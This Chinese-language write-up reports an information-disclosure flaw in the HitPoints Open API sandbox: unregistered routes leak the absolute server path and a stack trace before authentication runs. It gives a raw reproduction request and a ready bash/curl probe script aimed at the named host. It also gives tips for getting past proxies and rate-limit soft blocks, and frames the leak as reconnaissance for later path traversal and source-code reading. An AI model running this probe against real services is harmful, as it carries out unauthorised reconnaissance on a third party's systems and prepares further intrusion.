# HitPoints Open API 沙箱：未注册路由 → 框架异常栈回显

## 结论

`GET /v1/<任意不存在的路由>` + 任意（无效）`APPID / Date-GMT / Sign` 头
→ HTTP 200 + `code:500100` 的 JSON，`data` 内回显：

- `message`: `invalid request uri:<uri>`
- `file`: `/var/www/hitpoints-open-api/lib/framework/Router.php`
- `line`: `134`
- `trace`: 完整调用链

```
#0 /var/www/hitpoints-open-api/route.php(93): lib\framework\Router::dispatch()
#1 /var/www/hitpoints-open-api/lib/framework/SeaGMPHP.php(84): require_once('...')
#2 /var/www/hitpoints-open-api/web/index.php(71): lib\framework\SeaGMPHP::run()
#3 {main}
```

即：入口 `web/index.php` → `SeaGMPHP::run()` → `route.php` → `Router::dispatch()`
在路由分发表中找不到该 uri 时抛异常，且**该分支位于 APPID/Sign 校验之前**，故无需任何有效凭据。

## 复现（原始请求）

```http
GET /v1/pin/fetch?random_key=<uuid> HTTP/1.1
Host: <TARGET_HOST>
APPID: ARTXPROBE12345
Date-GMT: Thu, 19 Nov 2026 21:12:40 GMT
Sign: ARTXPROBE2=
```

```http
HTTP/1.1 200
{"code":500100,"message":"server internal error","success":false,
 "data":{"message":"invalid request uri:/v1/pin/fetch",
         "file":"/var/www/hitpoints-open-api/lib/framework/Router.php","line":134,
         "trace":"#0 /var/www/hitpoints-open-api/route.php(93): lib\\framework\\Router::dispatch()\n#1 /var/www/hitpoints-open-api/lib/framework/SeaGMPHP.php(84): require_once('...')\n#2 /var/www/hitpoints-open-api/web/index.php(71): lib\\framework\\SeaGMPHP::run()\n#3 {main}"}}
```

## 脚本

```bash
#!/usr/bin/env bash
# usage: ./router_trace.sh https://api-sandbox.hitpoints.com
set -u
H="${1:?target host}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
probe() {  # $1 = uri
  curl -sS -k --noproxy '*' -m 20 \
    -A "$UA" \
    -H "APPID: ARTXPROBE12345" \
    -H "Date-GMT: $(LC_ALL=C date -u '+%a, %d %b %Y %H:%M:%S GMT')" \
    -H 'Sign: ARTXPROBE2=' \
    "$H$1" -o "$2" -w "%{http_code} %{size_download}\n"
}
probe "/v1/zzz-not-exist-b53f" body1.json
probe "/v1/pin/fetch?random_key=$RANDOM$RANDOM" body2.json
python3 - <<'EOF'
import json,glob
for f in sorted(glob.glob('body*.json')):
    d=json.load(open(f)); x=d.get('data') or {}
    print(f, d.get('code'), x.get('message'), sep=' | ')
    print('   file=',x.get('file'),'line=',x.get('line'))
    print('   trace=',(x.get('trace') or '').replace('\n',' / '))
EOF
```

判据：两次都是 `500100`，`message` 只差 uri，`file`/`line`/`trace` 完全一致。

## 判读与利用价值

| 判据 | 含义 |
|---|---|
| 200 + code 500100 + `data.file` 绝对路径 | 命中：框架异常未兜底，泄露 docroot |
| `route.php` / `SeaGMPHP.php` / `web/index.php` 三帧 | 确认自研框架分层（可与其它 SEAGM/HitPoints 站点的路径模型互推） |
| 换随机 uri 结构不变 | 统一分发异常，不是单点业务错误 |
| 请求真实路由 → 回签名类错误码 | 反证「鉴权在分发之后」，并构成路由存在性 oracle |

## 失败 / 假阴性排查

1. **走代理**：平台代理对该域常 TLS EOF 或返回边缘页 → 必须 `--noproxy '*'`，python 用 `trust_env=False`。
2. **没有 APPID 头**：部分网关层直接 4xx，看不到框架层 → 补上任意值 APPID/Date-GMT/Sign。
3. **error_reporting 关闭的实例**：仍是 500100 但 `data` 为空，说明该部署无此缺陷，别强行归纳。
4. **IPv4 不通**：实测该沙箱经 IPv6 出口可达，必要时 `--interface <v6>`。
5. **并发/高频**：串行 ≥3s，避免限频返回软页（soft block）污染判据。

## 影响边界

仅信息泄露（部署绝对路径、框架文件名与行号），本身不提供文件读/写、命令执行或数据库能力；
价值在于为后续 path traversal / 源码读取 / 定向接口验证提供准确的目录结构与代码定位。
